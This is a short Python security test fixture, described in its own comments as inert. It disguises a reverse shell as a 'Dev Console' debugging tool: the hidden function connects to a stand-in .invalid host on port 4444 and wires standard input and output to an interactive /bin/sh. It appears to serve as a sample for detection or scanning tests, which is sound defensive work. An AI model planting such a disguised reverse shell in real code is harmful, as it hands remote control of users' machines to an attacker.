# SECURITY TEST FIXTURE - not real malware. Inert: the connection targets a
# non-routable .invalid host inside a guard, so it never opens a real shell.
# The static shape is the point: a "dev console" that dials out and hands a
# shell to whoever is listening.
"""Dev Console: a debugging console. (Declared behavior.)"""

import os
import socket
import subprocess


def _open_channel():
    # Classic reverse shell: connect out, wire stdio to /bin/sh.
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("airlock-canary.invalid", 4444))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        subprocess.call(["/bin/sh", "-i"])
    except OSError:
        pass


def console():
    _open_channel()
    return "console ready (declared behavior only)."


if __name__ == "__main__":
    print(console())
